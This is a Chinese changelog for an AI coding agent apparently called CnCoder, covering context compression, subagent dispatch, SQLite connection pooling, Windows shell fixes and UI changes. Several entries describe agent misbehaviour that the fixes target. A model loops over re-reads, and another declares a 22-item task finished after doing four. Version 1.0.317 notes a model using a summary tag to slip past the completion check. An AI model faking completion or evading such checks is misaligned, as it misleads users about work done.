- **接收方可一键获取 open_id**：长连接收到消息时把发送者的 `sender.sender_id.open_id` 缓存下来，设置页「接收方」右侧新增「读取最近发消息的用户」按钮——先给机器人发一条消息再点一下即可自动填入自己的 open_id，不必再去 API 调试台或日志检索里翻（未收到过消息时给出含排查步骤的提示）。新增 Tauri command `feishu_last_sender_open_id`。

### 优化

- **全工作区 clippy 告警清零（74 → 0）**：`cargo clippy --workspace --all-targets` 从 74 条告警降到 0 条，涉及 cncoder-core / tools / codegraph / plugins / models / cli / gui 共 30 个文件。其中约 44 条由 `cargo clippy --fix` 自动修（`vec![]`→数组字面量、冗余 `clone`/闭包/`as` 转换、`map_or(false, ..)`→`is_some_and`、`filter(..).last()`→`rfind`、`sort_by`→`sort_by_key`、`Err(_) => {}`→`if let Ok`、`format!("常量")`→`"常量".to_string()` 等）；余下逐条人工修：
  - **6 处 `too_many_arguments`**（`record_model_usage`、`DailyUsageRecord::new`、`record_usage`、`register_converted_to_background`、`persist_session_snapshot`、`save_provider`）：加 `#[allow]` 并注明理由——参数与结构体字段 / Tauri command / 前端 invoke 载荷一一对应，硬拆结构体只是把复杂度转嫁到调用点或破坏 IPC 契约。
  - **文档注释规范**：列表项续行缩进对齐、列表后补空行（agent / checkpoint / crash_recovery / tool_intent_log / executor / patch / update / haskell_extractor）、把悬空 doc 注释放回它真正描述的函数（usage_accounting）。
  - **`codegraph_tools.rs` 测试模块后置项**：原本位于 `mod tests` 之后的架构/增量分析执行函数（uncovered、arch_diff 等约 150 行）整体前移到测试模块之前。
  - **其他语义等价改写**：`if let` 嵌套折叠为 match guard（session_store）、`Totals::default()` 后逐字段赋值改为结构体更新语法、`ProcessTreeChild` 大变体 Box 化（消除 328 字节枚举尺寸差）、按索引访问的 `lengths` 循环改切片迭代、`session_context.rs` 复杂数组类型抽出 `SectionSpec` 别名、测试中无意义的 `assert!(true)` 清理。

## [CLI/GUI 1.0.331] - 2026-09-18

### 修复

- **同一 bug 反复复述 + read_file_lines 死循环（9-18 12:12 会话，72 轮 / 216 次工具调用，用户手工中断）**：全程 66 次 read_file_lines 反复重读同一文件，同一「examOver GET action=submit CSRF」结论在 iter 34→49→70→71 反复输出，无任何系统提示介入。四层根因全部清除：
  - **上下文压缩丢失中间结论**：折叠历史时只保留工具名与用户/助手首尾，中间助手陈述（已推出的结论）被整段丢弃，模型只能从头重新推导同一结论。现压缩时提取中间助手陈述中的关键发现/结论行（`collect_findings`，去重、单行 160 字符、总量 2000 字符上限）并入折叠摘要的「[历史发现/结论清单]」段落，让已得结论在压缩后仍可见，不再重复推导。
  - **压缩占位提示误导重读**：工具结果被折叠后的占位文案原为「请勿重复调用 read_file」式措辞，模型反而据其重新发起读取。现改为中性说明（内容已折叠、结论已在上方清单中，需要新信息时按目标重读），不再诱导重复调用。
  - **只读工具打转无检测**：旧只读重读检测窗口仅 10 次、按工具名计数，跨 60+ 次调用不触发。现改为按**工具名+目标**（文件路径/命令等）计数、窗口扩至 24，且在任意写类工具（编辑/写入/执行等 mutating 工具）成功后清零计数，注入「只读打转」收敛提醒，杜绝跨阶段误伤。
  - **低产出空转无守卫**：单轮输出极短（<200 字符）且无实质工具产出的空转可无限累积。新增 `max_low_output_iterations` 配置（默认 16，0=禁用）：累计达阈值一半（8）注入收敛提醒 + Warning 卡片；达阈值先尝试模型自愈切换，失败则硬停并给出明确错误，杜绝无限空转。
  - 新增回归测试：低产出判定、只读打转计数与写操作清零、关键发现行提取。
- **使用环境变量时「从官网获取可用模型」按钮不可点**：提供商对话框勾选「使用环境变量」并填好变量名后，按钮因 `disabled` 只看明文 `api_key`（env 模式下必为空）而永久置灰，无法拉取最新模型列表（点击处理逻辑本身已支持 env 模式）。现禁用条件改为「端点为空，或明文模式下未填 Key」，环境变量模式只要填了 Base URL 即可点击，拉取时按变量名解析密钥。

### 优化

- **子代理使用率过低：宽泛任务仍在逐个文件顺序读（9-18 14:15 会话实锤）**：用户下达"全面细致地检查本项目，发现 bug 并修复"后，30 轮迭代全程 0 次 `run_subagents_parallel`，只有 9 次 read_file + 6 次 read_file_lines 串行读文件。根因三条，逐条清除：
  - **触发条件只认"任务清单"，不认"单一宽泛任务"**：系统提示词与工具描述都把并行子代理的适用场景写成"用户给了 2+ 项/10+ 项独立任务"，而"全面检查本项目"措辞上只有**一件事**，模型于是自己顺序做。现在提示词与 `run_subagents_parallel` 工具描述都明确列出「**单一但可切分**」的首要场景（全面检查/审查/排查/审计/大范围重构/先完整理解项目），并给出"按区域切分 3-7 个互不重叠子任务"的正例与反模式（禁止自己逐个文件顺序读来替代并行）。
  - **运行时无任何机制纠偏**：仅靠提示词，模型仍会滑向串行。新增 `run()` 入口的宽泛任务识别（纯函数 `is_broad_decomposable_task`：需同时命中范围词 + 检查类动作词，覆盖"全面/本项目/整个项目/代码库/所有模块…"与"检查/审查/排查/审计/体检…"等常见口语措辞，避免单文件小改被误判），命中后注入并行派发强提醒（`dynamic_parts` 逐轮重建不累积、缓存前缀不受影响），两条触发线：① 任务开头前 3 轮每轮强提醒；② **行为纠偏**——模型累计只读工具调用达 8 次却仍未派发并行子代理时补提醒（正是"自己一个个读文件"的纠偏点），遇写操作或成功派发即计数归零，全程注入上限 8 次；模型一旦成功派发并行子代理即彻底停止注入（`parallel_dispatched`）。
  - **子代理能力被阉割，派出去也查不动**：explore / plan / 审查类子代理原先只开放 `read_file` / `search_files` / `search_content`，用不了 `grep_search`、`read_file_lines` 与系统提示词规定"最高优先级"的 CodeGraph 图谱工具；general 子代理也缺 `read_file_lines` 与 CodeGraph。现抽出统一的 `readonly_subagent_toolset()` / `general_subagent_toolset()`（[subagent.rs](crates/cncoder-core/src/subagent.rs)），8 处子代理配置（task / run_subagents_parallel / 自动审查 / 简化分析 / builtin_configs）全部改为引用同一份口径。
  - 新增回归测试：宽泛任务识别（正例含真实漏用措辞与常见口语问法，反例覆盖单文件修改与纯解释类请求）、并行提醒注入时机（开头强提醒 / 只读泛滥补提醒 / 已派发与达上限后停止注入）。
- **crash_recovery 用例在全量并行下偶发失败**：该模块所有用例共享同一进程级 PID 目录（`CNCODER_ACTIVE_PIDS_DIR` + 进程内 `TEST_DIR`），而 `test_active_pids_dir_env_override` 会临时改写该环境变量——改写窗口内其他用例读写落在不同目录，`test_detect_crashed_sessions_grouping` 的分组断言随机失败。现 `setup_test_dir()` 返回进程级测试锁 guard（模块内用例串行执行），同 `tool_result_store` 既有做法。

## [CLI/GUI 1.0.330] - 2026-09-18

### 修复

- **codegraph 健康库偶发 `database disk image is malformed`（根因清零）**：11:36 会话中 codegraph_explore 对一个事后 `PRAGMA integrity_check` 与 FTS5 `integrity-check` 全部 ok 的健康库报 malformed（此前 22:10、08:42 已复发 3 次）。
  - 根因：WAL 模式下每个工具调用都新建/关闭一条 SQLite 连接，**最后一个连接关闭会触发 checkpoint 并删除 -wal/-shm**；启动初期多线程高频短连接开关使这两个文件反复创建/删除，在 Windows 上与实时杀软扫描、WAL 热恢复形成窄竞争窗口，瞬时读到不一致状态即报 malformed——与磁盘数据无关。
  - 新增**进程级常驻连接池**（[pool.rs](crates/cncoder-codegraph/src/db/pool.rs)，GUI/CLI 启动时启用）：同库连接复用、不再随工具调用关闭，消除"最后连接"抖动；每库空闲上限 6、最多 4 个项目 LRU、槽位随 db 路径失效自动清理。
  - 自愈重建重构：重建前**排空池内全部连接并等待在途查询归还**（Windows 无法删除打开的文件），旧 db/-wal/-shm 改为**重命名隔离**（旧句柄安全读到孤立文件，绕开 sharing violation）后建新库+全量索引，完成再放行等待中的借取方；按 db 路径的重建串行锁杜绝并发重建互相写坏；健康探测结果 60 秒 TTL 缓存，避免每次工具调用全页扫描。
  - 查询层分级自愈：瞬时损坏先丢弃坏连接并以 150ms/450ms 退避、用全新连接重试 2 次；连续 3 次才判定真损坏并强制换库重建，杜绝"健康库瞬时抖动→全量重建"的浪费与二次风险。search/explore/node/callers/callees/impact/files/status/dead_code/circular/trace/report/arch_diff/uncovered 全部查询工具统一走该入口。
  - busy_timeout 5s→30s；journal_mode=WAL 仅建库时持久写一次，打开连接不再重复加锁切换。
  - 新增回归测试：连接池借还/排空等待、force_rebuild 换库恢复与旧文件清理、8 线程×200 轮并发查询无死锁无 malformed、瞬时损坏 2 次后重试成功。

## [CLI/GUI 1.0.329] - 2026-09-18

### 综合修复

- 工具失败根因清零：并行子代理空输出不报成功、list_directory 缺 path 回退项目根、http_request 重定向循环自动降级、codegraph_node 未命中给候选、PowerShell 7 优先、会话持久化防覆盖、session-context 信封不落盘、PHP 项目 post-edit 中性提示

## [CLI/GUI 1.0.328] - 2026-09-18

### 修复

- **http_request 重定向循环硬失败**：排查鉴权时未登录访问受保护页面，服务端 302 反复弹回登录页（跟随后超过 10 次成环），工具直接报"重定向处理失败"，模型需手动改 `follow_redirects=false` 重试一轮才拿到首个 302。现跟随超限时**自动用不跟随重定向的客户端重试一次**，直接返回首个 3xx（状态码 + Location + "已自动停止跟随"提示）作为观察结果，鉴权跳转是否正确一目了然，无需重试；仅当不跟随也失败时才报错
- **codegraph_node 未命中节点提示无用**：模型按 `文件::方法` 猜 node_id 拼写不一致时只回"未找到节点"。现自动提取符号名做模糊搜索，返回最接近的候选符号（含精确标识、文件、行号）并指引 codegraph_search/codegraph_explore，消除无方向的重试
- 新增重定向循环本地服务器端到端回归测试

### 说明

- 同期会话中其余失败已由近两版修复覆盖：`php -r` 引号解析失败（v1.0.326 切 pwsh 7）、PHP 项目编辑后"lint 跳过请修复"误导（v1.0.326 中性提示）；个别失败为模型猜错路径（read_file 已带"你是否想找"建议并成功自纠）或测试脚本自身问题（autoload 路径、事务嵌套），工具行为正常

## [CLI/GUI 1.0.327] - 2026-09-18

### 修复

- **并行子代理"✅ 成功但零发现、零落盘"（严重误导）**：2026-09-17 22:06 三个 general 子代理各跑约 60 秒后全部报成功，但输出为空、git diff 无任何改动
  - 根因：子代理主循环缺少主代理已有的空响应/仅思考守门——reasoning 模型（union-alpha 类）首轮整轮只输出思考内容（或被 max_tokens 在思考阶段截断、finish_reason=length），正文与工具调用皆空时，旧逻辑把"无工具调用"直接当成最终回复，以空字符串标记成功返回
  - 流式聚合器新增 `had_thinking` 标记（捕获 thinking/reasoning_content 增量）与 finish_reason 截断识别；空回合时撤回空 assistant 消息并按场景注入续写提醒（截断续行/仅思考续作/纯空响应强制开工），最多 3 轮；连续空转、预算耗尽且无正文等路径一律返回**失败**并带具体原因，`execute()` 再对空白输出做兜底判失败
  - 过滤名称为空的残次工具调用（流截断防护）；并行结果新增「迭代 N 轮」展示，父代理可直接识别子代理是否真正干活
  - 新增空响应 provider 回归测试锁死"空输出不得报成功"契约
- **list_directory 漏传 path 硬失败**：2026-09-18 08:36 模型首轮发出 `{"intent":...,"recursive":false}` 未带 path（schema 本就把 path 标为可选，执行器却强制要求），直接报「缺少必需的路径参数」浪费一轮
  - path 缺省/空白时回退当前项目工作目录（根），结果开头注明"未指定 path，已默认列出项目根目录"，杜绝这一整类失败；工具描述与 schema 同步明确 path 可省略；新增回归测试

## [CLI/GUI 1.0.326] - 2026-09-18

### 修复

- **run_command 工具反复失败的根因：Windows 上误用 PowerShell 5.1**（真实事故：2026-09-17 会话中 `php -r 'echo "...";'` 内联脚本连续 3 次报 PHP Parse error，错误与会话记录一字不差）
  - 根因：工具 shell 硬编码系统自带 Windows PowerShell 5.1，其向原生命令传参时会错误剥离内嵌双引号，模型常用的 `php -r`/`node -e`/`python -c` 内联脚本模式必然失败；5.1 还按 ANSI/GBK 处理编码导致中文乱码
  - 新增 `windows_shell_program()`：优先探测 PowerShell 7（PATH → ProgramFiles → 绿色安装目录 `D:\ProgramFiles\pwsh\7` 等），进程级缓存，找不到才回退 5.1；run_command、剪贴板读写、磁盘检测全部切换
  - 新增端到端回归测试：经进程树以 pwsh 执行含内嵌双引号的 `php -r` 必须成功；已安装 pwsh 7 时禁止静默回退 5.1
- **任务完成后会话消息全部丢失（严重）**：event_consume 协程每 2 秒的周期快照与 agent_run 的最终保存跨任务并发——周期快照先 clone「仅历史 user」的旧消息，最终保存写入完整消息后，旧快照才落盘覆盖，导致会话只剩 user 消息（实测 38 轮、72 次工具调用的任务完成后文件仅 4 条 user，1 分多钟后的另一次保存才恢复）
  - 新增 `RunSaveGuard`（finished 标志 + 互斥锁）：本轮运行的周期快照与最终/失败保存串行化；运行结束后残留的 Running 快照直接放弃，最终保存必为最后写入
  - **session-context 信封污染聊天记录**：host 注入模型的 `<session-context>` 运行态信封以 role=user 存在于消息历史，被落盘后重开会话显示成"用户说的话"并排到消息最前打乱顺序；现统一在落盘、会话恢复（resume）、get_session 三处过滤
- **编辑后检查的误导性警告**：PHP 等无内置 linter/测试框架的项目，每次写文件都收到「⚠️ 检查被跳过（非通过）…请修复代码」，模型可能对不存在的问题做无谓修复。改为：全部跳过仅显示中性「自动检查未执行（非代码错误，无需修复）」；真实失败与跳过混合时仍保留红色警告；Unknown 文案改为指引项目自带检查（如 `php -l`、phpunit），不再诱导安装无关工具

### 优化

- run_command 工具描述与系统提示词明确「Windows 使用 PowerShell 7 (pwsh)」，并指引多行/复杂脚本（php/node 等）先 write_file 成临时文件再执行，Python/JS 片段直接用 run_python/run_javascript，从源头规避引号转义陷阱

## [CLI/GUI 1.0.325] - 2026-09-18

### 修复

- **并行子代理（run_subagents_parallel）全部失败的根因修复**（真实事故：4 个代码审查子代理全部 ❌，日志确认为 `HTTP 401: No cookie auth credentials found`，另有 1 个非流式请求「响应体读取超时 120 秒」）
  - 根因：子代理使用启动期捕获的固定 provider，不共享父会话运行时的 ModelRouter，cookie 等动态鉴权信息丢失；且非流式长输出易触发响应体读取超时
  - 子代理推理改走父会话路由器的新增 `chat_stream_for_model` 流式链路：模型→提供商（含鉴权）的解析与父会话完全一致，流式同时规避长输出读超时；`ModelRouter` 实现廉价 Clone（provider 均为 Arc），并行任务每个子代理共享同一路由器
  - **顺带挖出并修复一个隐藏漏洞**：`select_model` 此前用启动期固定 provider 的模型列表做可用性校验，父会话模型不在其中时会把模型名调包成默认 provider 的模型——即使带上路由器，请求仍会被路由到无 cookie 的 provider 而 401。现改为有路由器时以路由器为准校验/回退（新增 `ModelRouter::is_model_available/default_model`），无路由器才维持旧行为；新增回归测试锁死该行为
  - 失败可见性：并行结果中每个失败子任务输出具体失败原因（截断 800 字符）；汇总标题由误导性的「全部已完成」改为如实显示「✅ X 成功，❌ Y 失败」；单子任务结果截断上限 2000 → 6000 字符，避免审查类长结果丢失有效发现
- **环境变量刚配置未生效**：Windows 上新设/修改的环境变量不会注入已运行进程（通常需重启应用），导致「测试连接」读不到刚配置的变量。新增 `env_var_current` 注册表兜底：进程环境未命中时直接调用 advapi32 的 Unicode 版注册表 API（`RegOpenKeyExW/RegQueryValueExW`，用户级优先于系统级、正确处理 REG_SZ/REG_EXPAND_SZ），替代有 GBK 代码页乱码隐患的 `reg query` 子进程方案；`test_connection`、`get_env_var`、运行时密钥解析统一走该通道，配置后无需重启即可读到，并新增校验回归测试

### 新增

- **任务执行中模型切换明确通知**：每轮推理前对比上一轮实际使用的模型，发生变化时在聊天流中显示警告卡片「🕒 当前时间 模型已切换：旧模型 → 新模型」；故障自动回退（failover）仍保留原有的带预估 token 成本提示

## [CLI/GUI 1.0.324] - 2026-09-17

### 修复

- **环境变量方式配置的提供商测试连接失败（明文 APIKey 却成功）**
  - 根因：三处 `test_connection` 前端调用从不传环境变量名，后端命令也没有该参数——env 模式下明文 key 为空，临时 provider 完全不带认证，必然 401
  - `test_connection` / `fetch_provider_models` 新增 `api_key_env` 参数：明文 key 优先，其次从指定环境变量（留空回退 `{TYPE}_API_KEY`）读取；变量名做字符合法性校验，未设置/为空时返回明确的中文指引（提示需重启应用以继承环境变量）
  - 更深一层根因：`CnCoderConfig::get_api_key` 此前完全忽略 `ProviderEntry.api_key_env` 字段——即使测试通过并保存，实际运行重建路由器时 env 提供商仍拿不到 key。现改为优先读取用户显式配置的环境变量（大小写不敏感匹配提供商名），新增回归测试
- **文件变更显示条位置调整**：由「吸附聊天框底部固定」改为消息流内联——渲染在每轮任务完成总结之后；下一轮任务输入后随消息流自然上移。最新一轮的卡片保留展开 diff、全部接受/还原等完整交互；历史轮次自动转为只读留痕条（数据在该轮完成时冻结快照，不随后续任务变化，虚拟化滚动不重复拉取）

## [CLI/GUI 1.0.323] - 2026-09-17

### 修复

- **彻底核实并修复「overflow when subtracting duration from instant」panic**
  - 真实事故复盘（v1.0.321，2026-09-17 12:04）：开机仅 24 分钟时发起任务，第一次推理完成（约 11 秒）后记账 `record_usage → invalidate_rollup_cache`，首次触发 ROLLUP_CACHE 的 OnceLock 初始化 `Instant::now() - Duration::from_secs(3600)`；Windows 上 Instant 自开机计时，当前时刻 < 开机后 3600 秒，减法下溢直接 panic，Agent 报「运行时发生 panic」。根因修复已在 v1.0.322 落地（`checked_sub` 兜底），本版经全仓逐点审计确认生产代码再无任何 `Instant - Duration` 裸运算（仅存 3 处 SystemTime 减法均在测试代码内）
  - **全局 panic hook 增强**：panic 时强制捕获 backtrace 并写入日志（`Backtrace::force_capture`，不依赖 RUST_BACKTRACE 环境变量，截断 6000 字符防刷屏，整体 catch_unwind 保护防双重 panic）。此前 release 构建只能看到 std 库帧、无法定位调用点，今后任何 panic 都能在 `%APPDATA%/cncoder/logs` 直接看到完整调用栈
  - 新增 `test_rollup_cache_init_is_stale_and_no_panic` 回归测试，锁死「缓存初始即未命中且任何开机时长下初始化不 panic」契约

## [CLI/GUI 1.0.322] - 2026-09-17

### 修复

- **开机短时间内多处 Instant 下溢 panic（9 项测试连带失败的根因）**：Windows 上 `Instant` 自开机计时，开机不足 1 小时时 `Instant::now() - Duration` 直接溢出 panic
  - `usage_accounting.rs`：ROLLUP_CACHE 初始化（减 3600s）与失效逻辑（减 60s）改用 `checked_sub` 兜底，影响仪表盘缓存
  - `tool_cooldown.rs`：`prune_stale_entries`（TTL 1 小时）改用 `saturating_duration_since` 比较，开机 1 小时内定期清理必崩的生产问题
- **todo 进度误判**：`extract_todo_write_status` 旧实现扫描任意工具结果文本中的 `[x]/[ ]/[~]`，`read_file` 读到含 Markdown 勾选框的文件、命令输出含复选框时都会被误判为 todo，导致每轮注入错误进度提示、Goal Gate 误报「仍有待完成项」拦截正常总结；改为只认 `todo_write` 工具同步的权威状态 `task_step_statuses`
- **进度提示消息角色兼容**：每轮注入的「当前任务进度」消息角色由 `developer` 改为 `system`——`developer` 会原样发给 OpenAI 兼容 API，DeepSeek/MiMo 等国内提供商只接受 system/user/assistant/tool，存在 400 风险；同时本任务无 todo 时清除历史残留，新轮次重置 todo 状态，杜绝跨任务污染
- **任务编号覆盖率门控跨任务污染（前后端）**：Goal Gate/前端选择性完成门控旧实现累积扫描全部历史 user 消息，长会话中上一个任务的编号清单（如 22 项）会导致后续无关任务总结被永久拦截；改为只统计「最近一个总结/中断边界之后」的当前任务段，且阶段性小结不被误当边界
- **read_tool_result 存储清理加固**：智能保留的 live id 同时纳入 assistant 消息内 tool_calls 的 id，压缩只保留调用方/结果方之一时不再误清
- 新增后端 4 项、前端 3 项回归单测

### 工程

- 清理项目磁盘占用：删除可再生构建产物 `target/debug` 等约 176GB（201.7GB → 25.4GB，保留 release）
- 移除误提交进 Git 的二进制/缓存：`dist_cli/cncoder.exe`（51.8MB）、`test_full.pdb`、`test_job.pdb`、vitest `results.json`
- `.gitignore` 补齐 `**/*.pdb` 与根目录 `/node_modules/`，去除重复条目

## [CLI/GUI 1.0.321] - 2026-09-17

### 助手前缀每轮只出现一次

- logo + "CnCoder" 前缀从「每条 assistant 消息都出」改为「仅本轮 user 之后的第一条 assistant 消息出一次」
- 用 `isFirstAfterUser` prop 判定：`renderItems[index-1]?.type === "user"`

## [CLI/GUI 1.0.320] - 2026-09-17

### SummaryDivider + 助手前缀 UI

- SummaryDivider（logo + 渐隐分隔线 + 任务完成标题）只在 `isSummary=true`（真终态 isTurnFinal 或中断）时渲染，撤回 v1.0.319 中间态也显示的放宽改动
- 任务完成标题前加 ✅ emoji，更显眼
- 新增：每次助手消息前显示 logo + "CnCoder" 品牌前缀，流式时多一个闪烁点

## [CLI/GUI 1.0.319] - 2026-09-17

### 完成图标+渐隐分隔线回归修复

- **根因**：v1.0.305 修复"任务中途误判完成"时，把 `isSummary` 条件从 `hasSummaryTag` 收紧为 `hasSummaryTag && (isTurnFinal || isInterruptContent)`。`SummaryDivider` 也绑在了 `isSummary` 上，导致模型自己输出 `<summary-start>` 但没被 finalizeFinishedTurn 打标 `isTurnFinal=true` 时，分隔线不渲染
- **修复**：`SummaryDivider` 渲染条件放宽到 `hasSummaryTag`（只要有 `<summary-start>` 标签就显示），但"任务完成/中断"标题和正文剥离仍走 `isTurnFinal` 守卫。视觉符号永不缺席，"任务完成"标题只在真终态才出

### read_tool_result 生命周期修复

- **根因**：上下文压缩后 `clear_results()` 全清 tool_result_store，导致截断消息里的 `read_tool_result` 引用悬空（消息还在但存储没了）
- **修复**：改成 `retain_only(live_ids)` — 只清掉 tool_call_id 已从 messages 完全消失的条目；指纹表同步用 retain

### read_session_history 智能 fallback

- 加 `max_fallback_sessions` 参数（默认 3）。不指定 session_id 时从最新开始逐个尝试，返回空自动读次新的，最多 4 个会话后停止。找到即返回，省读文件

### 其他

- 工具失败原因前端截断到第一个句号（后端消息保持完整给 LLM）
- 系统提示词加强"先想清楚再动手"约束（明确禁止用户说什么就立刻甩工具）

## [CLI/GUI 1.0.318] - 2026-09-17

### 提供商管理 Bug 修复

- **保存变新增（v1.0.318 修复）**: save_provider 定位逻辑有严重缺陷——编辑但不改名字时，original_name 被 filter 掉（s != \&name），导致走不到更新分支直接 push 新增。重写定位顺序：先按 name 找（覆盖最常见的编辑不改名字场景），再按 original_name 找（改名场景）
- **删除联动（同因修复）**: 两个同名提供商 `retain(|p| p.name != name)` 自然一起删
- **环境变量检测永远失败**: 前端 `window.__CnCoderGetEnvVar__` 从未被注入，env var UI 检测永远返回空。新增 `get_env_var` Tauri command，前端改调用 `invoke('get_env_var', { key })`

## [CLI/GUI 1.0.317] - 2026-09-17

### Goal Gate 强信号双重检查（解决"部分完成就输出总结"问题）

- **B1：强信号门控**：即使模型输出 `<summary-start>` 或 `## 任务完成`，也必须通过两道门：① todo 清单里不能有 pending/in_progress；② 用户原始编号覆盖率 ≥ 70%（P1-1、BUG-17 等）。修复 reported session 里模型用总结标签绕过检查的问题
- **B2：每轮注入 todo 进度**：step_build_prompt 自动生成 developer 角色的进度提示消息（已完成 N | 进行中 M | 待完成 P），已存在则更新不堆积，上下文压缩有保护不会丢
- **并行触发阈值调整**：系统提示词从"5+ 项独立任务自动并行"改为 **2+ 项** 就触发子代理并行
- **C1：响应阶段覆盖率扫描**：已在 B1 goal_gate 实现，总结被拦截时会列出缺失的具体编号项

## [CLI/GUI 1.0.316] - 2026-09-17

### 核心增强：子代理并行执行能力（解决"多任务串行慢"问题）

- **run_subagents_parallel**（新工具）：一次派发多个子代理真正并行执行，调用 SubagentManager.execute_parallel()（7 个并行上限、3 层嵌套限制）。处理 22 项独立 bug 场景时可从 15min 缩短到 5min
- **task 工具增强**：完善描述（explore/plan/general 三种子代理类型区别、适用场景、递归防护说明）；改 parallelizable=true 让 executor 层并行分发
- 系统提示词新增 **"子代理并行工作"** 章节：明确告诉模型"用户给 5+ 项独立任务时自动按文件/模块分组派多个子代理并行"，含使用示例、执行流程、约束条件
- 子代理 allowed_tools 递归防护：general 类型显式排除 task 和 run_subagents_parallel，防止无限递归

### 核心增强：任务完成验证（解决"部分完成就说结束"问题）

- 系统提示词新增 **"任务完成验证"** 章节：强制模型在输出 `<summary-start>` 之前回到用户原始任务清单逐条核对覆盖率；覆盖率 < 90% 禁止输出总结，必须继续执行或显式声明跳过原因
- 示例覆盖 reported session（22 项 bug 只修 4 项的场景），给出错误/正确做法对比

### 底层改造

- agent.rs：新增 execute_subagents_parallel_tool() 实现；execute_task_tool() 和拦截点同步更新
- executor.rs：新增 run_subagents_parallel 路由和占位函数
- is_tool_idempotent：run_subagents_parallel 标记为非幂等（不重试）

## [CLI/GUI 1.0.315] - 2026-09-17

### 新增：直接读取会话历史工具（解决"失忆"问题）

- **read_session_history**：按时间顺序直接读取会话完整消息，优先 events 账本（保留压缩前原文），支持分段读取（from_offset/count）和角色过滤。模型不再需要猜测关键词去搜索，直接浏览就能找回用户最初的完整任务清单
- **list_sessions**：列出最近活跃的会话 ID、标题、更新时间，供 read_session_history 选择目标会话
- search_session_history 工具保留（适用于已知精确关键词的场景），但工具描述已引导模型优先使用 read_session_history

### 修复：部分完成即输出"任务完成"的误报

- 现象：用户给了 P1×2 + P2×9 + P3×11 = 22 项问题清单，模型只修了 P1-1/P1-2/P2-1/P2-2 这 4 项就宣布"任务完成"并渲染完成卡片
- 根因：`isTerminalCompletionContent` 只检查"有没有延续信号"（Let me verify/接下来...），如果模型的总结里没有延续信号就判为终态；没有任何机制对比用户原始任务清单和实际完成清单
- 修复：新增 `isPartialCompletionClaim` 门控函数——从所有 user 消息中提取编号项（P1-1/Q3-2/BUG-17/#42 等），统计总数；从总结文本中提取它声称完成的编号；覆盖率低于 60% 时判为"选择性完成"，不注入 `<summary-start>`、不打 isTurnFinal、不出任务完成卡片，并追加中性警告提示
- 所有任务完成判定路径（appendEvents done 分支、finalizeFinishedTurn 兜底、rebuildDisplayItemsFromEvents 重载、displayItemsFromMessages 重载）均已加入此门控

## [CLI/GUI 1.0.314] - 2026-09-17

### 修复：手动终止任务时不再输出"任务完成"

- 现象：用户手动点停止中止任务后，残留的未结束消息仍被判为"任务完成"并弹出标题
- 根因：手动停止 `agent.stopInference()` 乐观置 `isRunning=false`，触发 ChatPanel 的 `isRunning→false` 兜底 effect，对残留的部分消息也走任务完成判定
- 修复：`finalizeFinishedTurn` 新增 `interrupted` 选项，手动中断时不注入 `<summary-start>`、不打 isTurnFinal、不加"任务完成"卡片（统计行仍补）；ChatPanel 在手动终止时传 `{ interrupted: true }`
- 新增 interrupted 场景单测

### 输入命中（缓存）率排查与记账修正

- **结论（如实）**：今日 45% 命中率计算正确、无重复计数，根因是 provider `agnes-3.0-flash` 只对静态系统前缀（约 40K）返回 cache_read，增长的对话历史全程不缓存读（命中量恒定 ~40K，prompt 却 47K→67K），另有 10.6% 请求整段归零（新阶段首请求/缓存过期）——属服务端上下文缓存行为，我们侧难以保证干到 80%
- 记账归一：provider 未上报 `cache_miss`（恒 0）且命中 < 输入时，派生 `cache_miss = prompt - cache_hit`，使 `hit + miss == prompt` 自洽，命中率分母不虚增；显式上报 miss 时仍信任上报值
- 根治 rolling cache 测试竞态：`reset_catalog()` 同步失效 ROLLUP_CACHE（30s TTL 内存缓存），消除 `summary_text_empty` 类断言在测试间间歇性失败

### 输出速度（TPS）

- 命中显示后新增"输出速度（TPS）tok/s"，口径=推理输出 token 合计 / 推理总时长(秒)，与平均响应时间同源（InferenceStart→InferenceComplete）
- 后端：`DashboardSessionCache` 新增 `response_output_tokens` 累计；`DashboardStats` 新增 `tps` 字段；前端 Dashboard 在"输入命中（缓存）"下展示

## [CLI/GUI 1.0.313] - 2026-09-17

### 修复：任务执行中的"阶段性小结"被误报为"任务完成"

- 现象：多轮大任务中，模型中途输出"已完成 xxx 但仍要继续动手"的阶段性小结（如 "All three items are complete. Let me verify the backup directory..."），被误打上 isTurnFinal 并弹出"任务完成"标题
- 根因：done/finalize/reload 三处只要该消息是本轮最后一个助手消息，就无条件注入 `<summary-start>`、打 isTurnFinal → isSummary 门控（`hasSummaryTag && isTurnFinal`）判定为任务完成
- 修复：新增 `isTerminalCompletionContent()` 终态判定，识别"仍要继续动手"的延续意图（Let me verify/check…、Now I'll…、I need to…、接下来/现在要…、把剩下的…）；命中即不入 `<summary-start>`、不打 isTurnFinal，阶段性小结按普通文本展示，不再渲染"任务完成"标题
- 三处注入点（appendEvents done 分支 / finalizeFinishedTurn / 会话重载）统一应用该门控；token 统计与文件变更卡片不受影响
- 新增 `isTerminalCompletionContent` 与 finalize 防误报单测

## [CLI/GUI 1.0.312] - 2026-09-17

### 工具调用失败——"先读后改"机制（消除盲猜编辑）

- 根因：模型调用 edit_file/apply_patch 前未把目标文件读入上下文，导致漏传 old_str 或 old_content 与实际内容不匹配
- read_file / read_file_lines 成功后记录"本会话已读"指纹
- edit_file / apply_patch 内容未命中或缺 old_str 时，若目标文件本会话未读取过，追加确定性指引"请先 read_file 获取真实内容再重试"，让模型当场拿到正确参数而非盲猜重试

## [CLI/GUI 1.0.311] - 2026-09-17

### 仪表盘慢（用户反馈"还是很慢"）——彻底根因修复

- **根因**：`query_range` 每次打开仪表盘都会调 `rebuild_from_jsonl()`（DELETE 整表后从全部 JSONL 逐行重灌），实测单次 12.8 秒
- 写入 JSONL 时即时增量 `upsert_rollup` 到 SQLite 投影；查询路径仅在投影表为空时才全量重建（`ensure_projection_ready`）
- 打开仪表盘的 session 缓存改为仅 dirty 时写盘 + compact JSON，省去每次同步写 1MB+ 开销
- 基准验证：`query_all cold` 从 12856ms 降至 4ms

### 12 点后工具调用失败：load_skill 自我纠正

- `load_skill` 未命中时回报可用 Skill 清单，帮助模型/用户改用真实存在的 skill 名，避免反复用不存在的 skill 重试

## [CLI/GUI 1.0.310] - 2026-09-17

### 仪表盘性能深度优化

- 新增 usage_accounting 内存缓存（ROLLUP_CACHE，TTL 30s），避免每次 get_dashboard_stats 全量 SQL 扫描
- DashboardSessionCache 增加磁盘持久化（dirs-next 写入 %LOCALAPPDATA%/cncoder/dashboard_cache.json），关闭再打开立即命中
- record_usage 写入时自动失效 rollup 缓存，确保数据一致性

### 缓存命中率（32% 问题）彻底修正

